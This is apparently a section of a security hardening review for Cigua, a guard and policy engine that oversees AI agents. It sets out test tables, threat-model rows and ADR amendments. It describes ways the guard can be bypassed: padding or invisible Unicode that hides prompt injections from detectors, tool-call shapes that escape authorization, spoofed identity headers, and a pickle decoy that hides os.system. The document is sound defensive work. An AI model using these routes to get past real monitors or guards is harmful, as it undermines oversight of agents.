| `TestApproverKeyCannotScan`, `TestTokenInTwoListsRefused` | `adapters/inbound/httpapi` | 403, and a start-up error | S-ID-4, S-ID-9 |
| `TestCredentialHeadersAllDropped` (cookie, APIM) and `TestBodylessCredentialRoute` | `guard` | No agent credential is forwarded | S-CRED-1, S-CRED-2 |
| `admission_test.rego`: `test_missing_passed_denies`, `test_problems_deny`, `test_no_required_denies` | `policies/rego/cigua` | Deny | S-REGO-1, S-REGO-2 |
| `flow_test.rego`: `test_unknown_mode_is_strict` | `policies/rego/cigua` | Holds | S-REGO-4 |
| `TestRenderKeylessExactSubject` | `adapters/outbound/kyverno` | Renders `subject`, not `subjectRegExp` | S-REGO-5 |
| `TestPluginUndeclaredIDFails`, `TestPluginNaNScore`, `TestRedactionRebuiltFromSpans` | `pluginrt`, `core/app` | Failure mode applies; the plugin's text is never forwarded unchecked | S-PLG-2 |
| `TestSpanBytesNonASCII` (Go guard plus the Python SDK) | `core/app`, `sdk/python` | `"é…john@x.com"` masks the e-mail | S-PLG-3 |
| `TestNormalizeDefaultIgnorable`: every `Default_Ignorable_Code_Point` is stripped or folded | `core/app` | Drift test against the Unicode property | S-NRM-1 |
| `test_windows_cover_all` (pytest) | `plugins/ml-detectors` | Every character of a 64 KiB input is in a classified window, or an "uninspected" error is raised | S-NRM-4, S-AIS-5 |
| `test_stack_global_decoy`, `test_memoize_before_string`, `test_bad_member_reported` (pytest) | `plugins/pickle-scanner` | Finding, or "not scanned" | S-PLG-9, S-PLG-10 |
| `TestOperatorListsPolicyNamespaceOnly` (envtest) | `adapters/inbound/k8s` | A policy in a tenant namespace is ignored (or scoped; Q1) | S-OP-1, S-OP-2 |
| `hack/fuzz-gate`: every `func Fuzz` is in `make fuzz` | `hack` | CI fails on an orphaned target | S-AIS-4 |
| e2e `phase4-guard.sh`: a pod in another namespace dials guard:9002 | `hack/e2e` | Connection refused (NetworkPolicy) | S-ID-1 |
| e2e `envoy-gateway.sh`: client sends `x-cigua-route: admin` and `x-cigua-peer: trusted`; the guard logs the gateway's values | `hack/e2e` | Client values never reach the guard (settles Q2) | S-ID-12, S-ID-6 |

### 5.3 New SEC rules (for ADR-0012 / `docs/expansion-plan.md` §2)

| ID | Rule | Why | Enforced by |
|---|---|---|---|
| SEC-21 | **Every inbound security port authenticates its caller.** ext_proc, Scan API and plugin gRPC use mTLS or a NetworkPolicy that names the only allowed client. A header that carries identity (XFCC, identity header, `x-cigua-*`) is read only from an authenticated gateway peer. | S-ID-1, S-ID-2, S-PLG-1; A12, G24 | Chart lint (`helm template` plus a policy check that each Service port has a NetworkPolicy), e2e |
| SEC-22 | **One strict parser per wire format, on both directions.** Replies get the same strictness as requests: no raw-text fallback for a body that claims to be JSON, SSE or NDJSON; duplicate keys refused with case folding and NUL; numbers kept exact. | S-PAR-1, S-PAR-5, S-IFC-6; G11, G15 | `TestReplyLenientJSONNeverText`, fuzz targets |
| SEC-23 | **Destination and identity parsing match the consumer's parser.** URL hosts follow WHATWG for special schemes; anything the parser cannot resolve is off the allowlist; one function serves flow, exfil and render checks. | S-IFC-3; D14, A47, G13 | `TestDestinationsMatchWHATWG`, `FuzzDestinations` |
| SEC-24 | **Policy inputs come from the gateway, not the client.** Server name, route, session and parent session are either set by the gateway before ext_proc or taken from Envoy attributes. A client value is recorded as untrusted and never matched. | S-ID-6, S-ID-12, S-IFC-5; G18 | e2e on every shipped gateway config |
| SEC-25 | **A plugin's output is untrusted input.** Ids are checked against Describe, scores clamped, messages capped, spans in UTF-8 bytes, and redacted text rebuilt or verified by the guard. | S-PLG-2, S-PLG-3; A12 | `pluginrt` tests, SDK contract tests |
| SEC-26 | **"Not inspected" is never "clean".** Every detector, scanner and extractor reports what it skipped (sampling, truncation, size limit, unreadable member). The guard applies the failure mode, and admission denies. | S-NRM-4, S-PLG-10, S-PLG-11, B43; A39 | Plugin contract (`checked_ids` / `uninspected`), pytest |
| SEC-27 | **A security test must fail without its control.** Each test of a bypass or invariant in `security-critical-code.md` has a mutation check (the control removed or the helper made an identity), and fuzz targets are gated. | S-AIS-2, S-AIS-3, S-AIS-4; G34, G35 | `hack/fuzz-gate`, a mutation job (go-mutesting or a hand-written list) in the nightly CI |

### 5.4 New threat-model rows (T189–T200)

| ID | Boundary | STRIDE | Threat | Planned mitigation | From |
|---|---|---|---|---|---|
| T189 | 1 | S/E | A pod in the cluster opens an ext_proc stream to the guard, names any agent through XFCC, and gets a credential minted, approvals spent and decisions recorded in that agent's name | NetworkPolicy and mTLS on 9002; identity headers only from the gateway peer (SEC-21) | S-ID-1 |
| T190 | 1 | T/E | A client sets `x-cigua-peer`, `x-cigua-route` or `x-cigua-session` to pick a lenient AgentPolicy server, profile or a clean flow session | Envoy attributes or gateway-set headers (SEC-24); session binding (ADR-0044) | S-ID-6, S-ID-12, S-IFC-5 |
| T191 | 4 | T | A hostile upstream or MCP server sends a reply its client reads (BOM, UTF-16, NaN, trailing bytes, wrong Content-Type, bare-CR SSE) but the guard reads as raw text or not at all, so tool calls and untrusted content escape authorization and taint | Strict reply parsing (SEC-22); MCP fallback labelled as a tool result | S-PAR-1–3 |
| T192 | 4 | E | A tool call in a shape the guard does not know (Chat `custom`, `local_shell_call`, `computer_call`, `apply_patch_call`) is executed by the client without authorization | Every shape in `callTypes` and the stream walker; a table test per provider reference | S-PAR-4 |
| T193 | 4 | T | A provider-run tool (web fetch, code execution, remote MCP) returns attacker content in the response; it is labelled `model` and a later client tool call is decided against a clean session | Response-side result blocks labelled untrusted; optional policy to refuse hosted egress tools (Q3) | S-IFC-1 |
| T194 | 1/4 | I | Data leaves through a destination the guard parses differently from the HTTP client (userinfo with `,` or `;`, `\`, `//host`, bare IP, IDN, new TLD) | WHATWG-compatible parsing, fail closed (SEC-23) | S-IFC-3 |
| T195 | 1 | T | Two different calls share an approval hash (integers above 2^53, duplicate keys inside `arguments`), so one approval runs a different call | Exact numbers and duplicate refusal before hashing | S-IFC-6 |
| T196 | 2 | T/I | A compromised or impersonated plugin forges detections, scores or a "redacted" body that rewrites the reply, or a span unit mismatch leaves PII unmasked | SEC-25; mTLS to plugins (SEC-21) | S-PLG-1–3 |
| T197 | 1 | T | Padding pushes an injection outside the windows a detector samples or past its token limit, and the detector reports clean | SEC-26; full coverage or "uninspected" | S-NRM-4, S-NRM-7 |
| T198 | 5 | T/E | A model file hides a dangerous global from the pickle scanner (stack decoy, memo shift) or in a member the scanner skips silently, and is admitted | Stack-accurate opcode walk; "not scanned" findings; picklescan `--strict` | S-PLG-9–11 |
| T199 | 5 | E | An attestation without `passed`, an empty requirement list or a regex-matched keyless subject admits an artifact | Rego `not x == true`; required list non-empty; exact `subject` | S-REGO-1, S-REGO-2, S-REGO-5 |
| T200 | 6 | E | A tenant-namespace AgentPolicy, SecurityProfile, GatewayPolicy or AgentQuarantine changes decisions or pod labels for other namespaces | Policy namespace only, or namespace-scoped matching (Q1) | S-OP-1–3 |

### 5.5 ADRs and amendments

| ADR | Title | Decision in one line | Spot-checks |
|---|---|---|---|
| ADR-0042 | Authenticated guard edge | ext_proc and Scan API accept only the gateway (mTLS plus NetworkPolicy); identity and `x-cigua-*` headers are read only from that peer; the chart fails without `guard.allowedClients`. | S-ID-1–3, S-ID-12 |
| ADR-0043 | Policy inputs from Envoy attributes | MCP server, route and cluster come from `xds.*` attributes via `request_attributes`; `x-cigua-peer` and `x-cigua-route` are optional, gateway-set and recorded; route-level header modifiers are not used for policy inputs on Envoy Gateway. | S-ID-6, S-ID-12, B57 |
| ADR-0044 | Session identity | The session id is bound to something the agent cannot pick: a signed claim from the framework hook, the gateway (connection or JWT `sid`), or the Scan API key's task. An agent with live untrusted content that opens an unknown session gets `unknown_session` and is held. Budgets for `maxCalls` count per (grant, agent). | S-IFC-5, S-CON-2 |
| ADR-0045 | Signed policy bundles (SEC-10) | The policy directory and config bundle are a DSSE envelope verified in `opa.New` with a key from the chart; unsigned bundles run only with `--allow-unsigned-policy` and show as a coverage gap. | S-REGO-3 |
| ADR-0046 | Plugin output is untrusted | SEC-25 and SEC-26 in the contract: `plugin.proto` gains a span unit (bytes), `checked_ids` and `uninspected`; the guard rebuilds redactions; mTLS to plugins by default in the chart. Bumps `cigua.plugin.v1` compatibly (new fields only). | S-PLG-1–4, S-NRM-4, B43 |

**Amendments.** These were recorded as "Known gaps" sections in the ADRs, and the decisions are unchanged until each fix lands:

- **ADR-0005 (Kyverno):** keyless identities render as exact `subject`, and wildcards need an explicit field. The ImageValidatingPolicy sets `validationConfigurations` for digest pinning. The Kyverno and SPIRE charts are pinned, with a floor that vendors cosign 3.1.6 or later. (S-REGO-5, S-SC-2)
- **ADR-0010 (normalization):** the strip set is defined as Unicode `Default_Ignorable_Code_Point` plus the Hangul fillers and Braille blank, with a drift test. Base64 inside compact JSON values and `data:` URIs is decoded. Decoded text is folded again. One normalizer is used by the guard, Bench and the agent-config scanner. §3 (redaction from a variant-only detection) states what happens to instances it misses. (S-NRM-1–3, S-NRM-5, PLG-05)
- **ADR-0015 (inspect by default):** §4 lists the tool-call shapes by name and requires a table test per provider. §8 covers top-level JSON strings. A new section says a reply that claims to be JSON or a stream and cannot be read strictly is refused, never inspected as text. (S-PAR-1–4, S-PAR-6)
- **ADR-0016 (flow control), amendment 3:**
  - Provider-run tool results are untrusted in both directions.
  - Role-less history items are model text.
  - The guarantee states the session-identity condition (ADR-0044) and the parser condition (SEC-23).
  - The text says which hosted tools the guarantee does not cover (Q3).
  - The two amendments disagree, and the text needs to pick one. Amendment 1 says "a caller cannot mark content trusted". Amendment 2 §2 says the SDK path "trusts the labels the caller sends". The code follows amendment 2: the Scan API copies every caller attribute (`api.go:197-200`), and `ProvenanceOf` labels `role=system` trusted (`flow.go:117-118`). A tool-result direction still wins, so the impact is limited to PROMPT-direction content (V). Either require an operator-granted right for `role=system` on `/v1/scan`, or delete the amendment 1 sentence. (S-IFC-1–3, S-IFC-5)

### 5.6 Backlog

Every open gap is a row in `docs/backlog.md`, under "Hardening review (2026-12-04)". B144 to B205 are spot-check failures, and each row names its S-id. B206 to B210 are items from this report that were not spot-check failures:

- B206: path- and tenant-scoped egress allowlists.
- B207: taint through files the agent writes and reads back.
- B208: encrypted reasoning items.
- B209: A2A ids bound to the caller.
- B210: catalog mapping to OWASP 2026 and new ATLAS techniques.

Items already in the backlog that the review confirmed are B43, B57, B58, B64, B80, B94, B129, B138 and B142.

## 6. Doc claims that are weakened or contradicted

The Kind column says what kind of problem each claim has:

- **Code:** the code at the cited line does not do what the doc says (V or A as before).
- **Research:** the code matches the doc, but a finding in section 2 shows the claim is weaker than it reads.
- **Docs:** two Cigua documents disagree.

Quotes are kept short; the rest is paraphrase.

| # | Claim | Where | What weakens or contradicts it | Kind | Suggested doc change |
|---|---|---|---|---|---|
| 1 | An injected instruction "can no longer move money or exfiltrate data on its own" | ADR-0016 Consequences; amendment 1 "What the guarantee covers" | Four holes. Provider-run tool results are labelled `model` (S-IFC-1). An MCP reply on the raw-text fallback is RESPONSE, not untrusted (S-PAR-1). A new client-chosen session starts clean (S-IFC-5). Some destinations the URL tokenizer misses are never checked (S-IFC-3). | Code (V) | Amendment 3 (section 5.5). State the conditions: gateway-set session, strict reply parsing, client-run tools only. |
| 2 | "a URL-like token that does not parse counts as off the allowlist" | T141; ADR-0016 amendment 2 | True only for tokens containing `://`. `https:\\host`, `//host`, a bare IP with a path, IDN hosts and TLDs outside the list yield no destination at all (`flow.go:1037-1077`). Comma or semicolon userinfo yields the wrong host. | Code (V) | Narrow the claim now. Restore it after SEC-23. |
| 3 | "A body the guard cannot read the way the upstream will is refused" | ADR-0015 §3; comment at `guard.go:244-246` | A reply that fails strict parsing becomes raw text (`guard.go:283`), so tool calls in it are not authorized. | Code (V) | Fix S-PAR-1, or say that replies fall back to text. |
| 4 | Tool-call fragments are joined per call for OpenAI, Anthropic and Open Responses | ADR-0015 §4 | Chat `custom` calls are skipped in streams, and `local_shell_call`, `shell_call`, `computer_call` and `apply_patch_call` are not call types (S-PAR-4). | Code (V) | List the supported shapes by name, with a table test. |
| 5 | "Every string is inspected" and a field the parser does not know "is inspected, not skipped" | ADR-0015 §1; critical-code §1 | `p.skipTree(tc)` skips a Chat stream tool call that has no `function` key without inspecting it (`protocol.go:1337`). Top-level JSON strings are not walked (S-PAR-6, A). | Code (V, A) | Fix it, then extend `FuzzCanary` to replies and streams. |
| 6 | `FuzzCanary` checks that a marker in any string of any JSON body reaches a detector or is refused | ADR-0015 §8 | The target fuzzes requests only (A). The canary cases in `bypass_test.go` include `esc()` cases that are no-ops (S-AIS-2, V). | Code | Add `FuzzCanaryReply` and fix `esc()`. |
| 7 | A detector that fails on oversized content blocks it (fail closed for padding) | T129; ADR-0015 §6 | The guard side holds. But the ML plugin classifies at most 12 windows of 2,000 characters and truncates at 512 tokens, and reports success (S-NRM-4). Padding defeats detection without any failure the guard can see. Research: Prompt Overflow (A39, 2026-05-22). | Code (V), Research | Add a T197 row. The plugin must report "uninspected" (SEC-26). |
| 8 | Normalization is "shared by the guard and Bench so both see the same text" | critical-code §11 | The agent-config scanner has its own normalizer (`structure.go:355`). Bench and the guard window differently (`bench.go:152` vs `window.go:77`, A). | Code (A) | Fix the claim, or merge the code (ADR-0010 amendment). |
| 9 | Format characters are stripped before confusables are folded (and similar) | ADR-0010 | The strip set misses the Hangul fillers, U+206A–206F, U+FFF9–FFFB and others (S-NRM-1, V). Research: invisible-character smuggling at scale (A35, 2026-09-03). | Code (V), Research | Define the set as `Default_Ignorable_Code_Point` plus extras. |
| 10 | Variant-only detections "never supply redacted content" | ADR-0010 §3 | Holds for variants, but a **plugin's** `redacted_content` is forwarded verbatim (S-PLG-2). Spans from the Python SDK are code points while the guard masks bytes (S-PLG-3). Redaction can miss PII in either case. | Code (V) | ADR-0046. |
| 11 | "Decode depth" is a budget | SEC-04 | No depth limit exists beyond `encoding/json`'s 10,000 levels, and the walkers run after it (S-PAR-8, A). | Code (A) | Add the budget, or drop "decode depth". |
| 12 | Content-Encoding is decoded, and any undecodable body is blocked | T100 | Only the first `Content-Encoding` header line is read (S-PAR-9, V for the code). | Code (V), P | Merge repeated headers, and test it. |
| 13 | Every parser of untrusted bytes is fuzzed | SEC-03 | Four targets exist but are not run in CI: `FuzzQueryCredential`, `FuzzDecodeReplies`, `FuzzSafeRelPath` and `FuzzParseRef` (S-AIS-4, V). | Code (V) | Add them, plus `hack/fuzz-gate`. |
| 14 | "mTLS everywhere with SPIFFE identities"; every component gets a default-deny NetworkPolicy | SEC-07; T3 | The guard has no NetworkPolicy and no gRPC credentials on ext_proc (S-ID-1, V). Plugin gRPC is plaintext by default (S-PLG-1, V). | Code (V) | ADR-0042, ADR-0046. |
| 15 | `--identity-header` "only when the gateway overwrites it" | T9 | The chart turns it on by default (`values.yaml:39`). Whether Envoy Gateway's `claimToHeaders` removes a client copy when the claim is missing depends on the Envoy version (fix in 1.40.0). | Code (V), P | Answer Q4. Default it off, or document the Envoy floor. |
| 16 | The credential broker is reachable by "the guard only" | T110 | The broker side holds (mTLS caller allowlist). But anyone who can reach the guard's ext_proc gets credentials minted through it and returned in the header mutation (S-ID-1, S-CRED-4). The boundary has moved to the guard's unauthenticated port. | Code (V) | T189. |
| 17 | "Whatever credential the agent sent is removed" | critical-code §5 | `cookie` and `ocp-apim-subscription-key` are not removed (S-CRED-1, V). A body-less request on a credential route gets no replacement (S-CRED-2, A/P). | Code | Fix, and list the headers in the doc. |
| 18 | "Three principal kinds with disjoint rights" | critical-code §3; ADR-0015 §7 | Approver keys reach `/v1/scan`, `/v1/toolcall` and `/v1/plans` (S-ID-4, V). A token in two lists resolves by list order (S-ID-9, V). | Code (V) | Fix S-ID-4 and S-ID-9. |
| 19 | "The agent's own identity or key never approves its own action" | critical-code §2 | `approver == a.Agent` compares a key name with a SPIFFE id, so it never matches when keys are used (S-ID-11, V). | Code (V) | Fix, and test with a bound key. |
| 20 | "A grant's last call cannot be spent twice" | critical-code §2 | True in kubestate (CAS). Not true in memory: the check and the increment are separate (S-CON-1, V). | Code (V) | Fix (4-line diff). |
| 21 | `maxCalls` "bounds matching calls"; `--max-calls` is the "maximum calls" | `api/v1alpha1/agent_types.go:43`; `cmd/cigua/wire_agent.go:99` | Counted per (grant, agent, session), and the client picks the session (S-CON-2, S-IFC-5, V). | Code (V) | ADR-0044, or say "per session" in the field doc and CLI help. |
| 22 | "Policy changes only through signed bundles … The operator rejects unsigned bundles" | SEC-10; T5 ("bundle embedded in signed binaries") | No signature code exists in `adapters/outbound/opa` (S-REGO-3, V). The embedded bundle is signed with the binary, but a policy directory or ConfigMap bundle is loaded unsigned. | Code (V) | ADR-0045. Until then T5 should say "embedded bundle only". |
| 23 | "Artifacts are admitted only with verified signatures and attestations" | critical-code §9 | A scan attestation without `passed` is admitted (S-REGO-1). With no requirement list everything is admitted, and `problems` are ignored (S-REGO-2). A keyless subject renders as an unanchored regex (S-REGO-5). All V. | Code (V) | Fix, and add Rego tests. |
| 24 | Signing: "Identities, not keys, are pinned in policy" | `docs/operations.md:87` | The rendered Kyverno policy matches identities as `subjectRegExp`, which is a substring match unless anchored (S-REGO-5). | Code (V) | Render `subject`. |
| 25 | The pickle scanner never loads, and scanners select by content and unwrap archives | T7, T19, T133 | The STACK_GLOBAL decoy hides `os.system` (S-PLG-9, V). Oversize files, unreadable or encrypted members and zip open failures return nothing (S-PLG-10, V). modelscan's skipped files are ignored, and picklescan runs without `--strict` (S-PLG-11). Research: picklescan #79 (2026-10-13), modelscan #338–#388. | Code (V), Research | Fix, and add a T198 row. |
| 26 | "A caller cannot mark content trusted" | ADR-0016 amendment 1 | Amendment 2 §2 says the SDK path "trusts the labels the caller sends". The code agrees with amendment 2: `role=system` on `/v1/scan` is trusted (`api.go:197-200`, `flow.go:117-118`, V). | Docs and code | Pick one (section 5.5). |
| 27 | Explained mode "lets no attacker privileged or egress call run" in the dev-split replay | ADR-0016 amendment 2; `hack/eval/agentdojo` | The replay is model-free, and the README already says so. Research: simple firewalls also "solve" AgentDojo, and an adaptive cascade raises attack success to 30–75% (D34, 2026-03-23). Only 6 of 97 tasks need dynamic planning (D33, 2026-02-03). The replay cannot tell IFC apart from a cheaper filter. | Research | Keep the numbers, and add a sentence on what a replay cannot show. Plan an adaptive arm (Bench). |
| 28 | Frameworks mapped: "OWASP Top 10 for LLM Applications 2025" | `README.md:364`; `docs/architecture.md:56`; `catalog/detections.yaml` | Accurate but stale. OWASP published the 2026 list (A49, 2026-08-03), and MITRE ATLAS added AML.T0110 Agent Tool Poisoning and others (A50, 2026). | Research | Add a 2026 column, keeping 2025 for existing reports. |
| 29 | The tool-call contract treats an MCP `tools/call` server as the policy's server | `docs/agent-security.md`, AgentPolicy `server` | The server name comes from `x-cigua-peer` or `:authority`, which a client sets unless the gateway overwrites it (S-ID-6, V). | Code (V) | ADR-0043. |

## 7. What to watch

These are the sources most likely to produce the next finding of the kinds in this report. For each one, the trigger says what should start work.

| Watch | Why it matters to Cigua | Where | Trigger, then action |
|---|---|---|---|
| **MCP spec revisions** after 2026-07-28, and the Go, Python and TypeScript SDK advisories | The guard parses MCP itself. Header and body matching, `inputRequests` and `$ref` changed in the last revision (D42), and the SDKs had JSON case-folding and duplicate-key CVEs (V10). | modelcontextprotocol spec repo releases; GHSA for `modelcontextprotocol/*` | A new message shape or header → table test, then the parser. A parser CVE in an SDK → check whether Cigua's parser disagrees in the same way (S-PAR-5 class). |
| **Provider API changelogs** (OpenAI Responses and Chat, Anthropic Messages, Gemini, Bedrock Converse) | New tool-call and server-tool shapes appear every few months, and each unknown shape is an unauthorized call (S-PAR-4) or an unlabelled result (S-IFC-1). | Provider changelogs | A new `type` with `name` plus `arguments`, `input` or `action` → add it to `callTypes` and the stream walker the same week. Add a row to `TestEveryToolCallShapeAuthorized`. |
| **Envoy and Envoy Gateway releases** | ext_proc ordering, `claim_to_headers` sanitizing (1.40.0), path normalization CVEs (CVE-2026-73553), and whether `xds.*` attributes reach ext_proc (ADR-0043) | envoyproxy security advisories; Envoy Gateway release notes | Any change to ext_proc, header mutation or route filter order → rerun the Q2 e2e. A path-normalization CVE → check `providers.go:48-61` against the new behaviour. |
| **Go releases**: `encoding/json` v2 status and `net/url` fixes | json v2 refuses duplicate names and matches case-sensitively by default, which would close the S-PAR-5 and S-IFC-6 classes. `net/url` keeps getting parser-differential fixes (G13). | go.dev/doc release notes; Go vulnerability database | json v2 stable → plan a migration of `decodeJSON` and `parseArgs`. A `net/url` fix → rerun `TestDestinationsMatchWHATWG`. |
| **Kyverno, cosign and Sigstore advisories** | GHSA-m887 (cosign, 2026-12-03) is days old. The Kyverno chart is unpinned (S-SC-2). | GHSA for `sigstore/cosign`, `kyverno/kyverno` | Any advisory → bump the pinned floor in the e2e and in ADR-0005. |
| **Pickle and model-format scanner work** (picklescan, modelscan, fickling, PyTorch `weights_only`, new archive formats) | T7, T19 and T133 rely on the scanners, and bypass research appears monthly. | GitHub issues and releases; arXiv "pickle deserialization" | A new bypass class → add a fixture to `bench/datasets/scanners/corpus` before fixing. |
| **Detector-evasion research** (Prompt Overflow, BRANCH, invisible Unicode, chat-template injection) | Every one of these hits the chat path, where flow control does not help. | arXiv cs.CR weekly; MSRC and vendor threat blogs | A new evasion → Bench sample first (ADR-0009), then the normalizer or detector. |
| **Attacks on information-flow defenses** (CaMeL-style systems, taint laundering through compaction, memory and files, hosted tools) | They target ADR-0016's guarantee directly (D3, D36, A45). | arXiv; dev.to and security blogs (mark single posts as such) | An attack that works on the taint or explained mode → reproduce in `agentflow` and add to `TestFlowEvasionForms`. Update the amendment's "does not cover" list. |
| **Agent benchmarks and their critiques** (AgentDojo, AgentDyn, MCP-SafetyBench and successors) | Cigua's agent evidence is a model-free replay (row 27 in section 6). | arXiv; benchmark repos | A benchmark with live models and adaptive attackers → add it as a Bench arm, and publish the result whatever it shows (ADR-0018). |
| **OWASP and MITRE ATLAS updates** | The catalog mapping is already one revision behind (A49, A50). | genai.owasp.org; atlas-data changelog | A new list or technique → update the catalog columns and OSCAL mappings. |
| **CRS, Coraza and libinjection releases** | CRS 4.25.x and libinjection-go under 0.3.7 are affected (V01–V03). There has been no coraza-coreruleset release after v4.25.0. | GHSA for `coreruleset`, `corazawaf`, `libinjection-go` | A release → bump, and run the Coraza Bench gate. |
| **OPA, Regal and OPA-Envoy advisories** | Undefined-versus-false bugs (G19) and path differentials (CVE-2026-26205) recur. | OPA releases; Regal rule additions | A new Regal bug rule → add it to CI (REGO-07). |
| **Kubernetes operator confused-deputy research** | AgentQuarantine and policy listing are cluster-wide (S-OP-1–3). Kyverno had CVE-2026-22039. | NDSS and USENIX papers; Kubernetes SIG Security | Applies once Q1 is answered: a new class → envtest case. |
| **Reports on AI-generated code** (Veracode, IOActive, SusVibes successors) | Cigua is mostly AI-written. The smells found here (fail-open fallbacks, no-op test helpers, orphaned fuzz targets) are the patterns those reports measure. | Vendor reports; ICML and USENIX | Each new pattern → an AIS checklist item and, if it can be automated, a `hack/` gate. |
| **Agent-written PRs to Cigua itself** | G38: security-test expectations get changed or skipped without a stated reason. | Cigua's own PRs | Any diff that touches a test listed in `security-critical-code.md` → second review (CODEOWNERS already) and a mutation check (SEC-27). |
